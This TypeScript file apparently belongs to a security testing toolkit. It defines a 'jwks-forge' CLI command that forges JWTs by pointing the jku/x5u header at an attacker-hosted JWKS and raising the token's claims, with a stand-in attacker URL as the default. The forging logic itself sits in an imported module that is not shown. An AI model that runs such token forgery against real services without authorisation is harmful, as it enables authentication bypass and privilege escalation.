import { command } from "../../cli/shared.js";

export default command({ usage: "jwks-forge <token> <oracleUrl> <outdir> --jwks-url U", desc: "JWT jku/x5u header forgery (attacker JWKS + claim elevation)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
const [token, oracleUrl, dir] = positional as [string, string, string, ...string[]];

const { probeJwksForge } = await import("../../domain/jwtJwksForge.js");
let elevate: Record<string, unknown> | undefined;
if (typeof flags["elevate-json"] === "string") { try { elevate = JSON.parse(flags["elevate-json"]) as Record<string, unknown>; } catch { console.error("bad --elevate-json"); return 2; } }
const r = await probeJwksForge({ token, oracleUrl, jwksUrl: String(flags["jwks-url"] ?? "https://attacker-velric.example"), outputRoot: dir, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), elevate, kid: typeof flags.kid === "string" ? flags.kid : undefined });
out({ supported: r.supported, forged: r.forged, evidence: r.evidence, artifacts: r.artifacts });
return r.forged ? 0 : 1;
} });
